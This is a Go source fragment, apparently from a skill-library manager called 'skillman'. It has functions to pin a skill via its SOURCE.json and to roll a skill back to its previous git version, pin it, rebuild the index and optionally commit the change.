	if err != nil {
		return err
	}
	defer unlock()
	return setLibraryPin(name, pinned)
}

func setLibraryPin(name string, pinned bool) error {
	p := filepath.Join(SKILLS, name, "SOURCE.json")
	if !Exists(p) {
		return errf("%s: no SOURCE.json (no upstream to pin against)", name)
	}
	s := LoadOMap(p)
	if pinned {
		s.Set("pinned", true)
	} else {
		s.Delete("pinned")
	}
	return WriteJSON(p, s)
}

// Rollback restores skills/<name> to the version before the last commit that touched it, and pins it.
func Rollback(name string, commit bool) (string, error) {
	if err := CheckName(name); err != nil {
		return "", err
	}
	unlock, err := DirLock(SKILLS)
	if err != nil {
		return "", err
	}
	defer unlock()
	r := Git([]string{"log", "-n", "1", "--format=%H", "--", "skills/" + name}, LIB, 60)
	last := strings.TrimSpace(r.Stdout)
	if last == "" {
		return "", errf("%s: no git history", name)
	}
	if Git([]string{"cat-file", "-e", last + "^:skills/" + name + "/SKILL.md"}, LIB, 30).Code != 0 {
		return "", errf("%s: did not exist before %s (nothing to roll back to)", name, short(last, 8))
	}
	if err := requireCleanLibrary("skills/" + name); err != nil {
		return "", errf("%s: %v", name, err)
	}
	rm := Git([]string{"rm", "-rq", "--", "skills/" + name}, LIB, 60)
	if rm.Code != 0 {
		return "", errf("rollback failed: %s", tail(rm.Stderr, 200))
	}
	co := Git([]string{"checkout", last + "^", "--", "skills/" + name}, LIB, 60)
	if co.Code != 0 {
		Git([]string{"checkout", "HEAD", "--", "skills/" + name}, LIB, 60)
		return "", errf("rollback failed: %s", strings.TrimSpace(co.Stderr))
	}
	if Exists(filepath.Join(SKILLS, name, "SOURCE.json")) {
		if err := setLibraryPin(name, true); err != nil {
			return "", errf("%s rolled back but the pin could not be saved: %v", name, err)
		}
	}
	if _, _, _, err := RebuildIndex(true); err != nil {
		return "", errf("%s rolled back but the index could not be rebuilt: %v", name, err)
	}
	if commit {
		msg := fmt.Sprintf("Roll back %s to %s^ (pinned)", name, short(last, 12))
		if err := commitLibrary(msg, []string{"skills/" + name, "INDEX.md", "INDEX.json", "VALIDATION.md"}); err != nil {
			return "", errf("%s rolled back and pinned on disk: %v", name, err)
		}
	}
	return fmt.Sprintf("%s rolled back to %s^ and pinned (unpin: skillman library unpin %s)", name, short(last, 12), name), nil
}
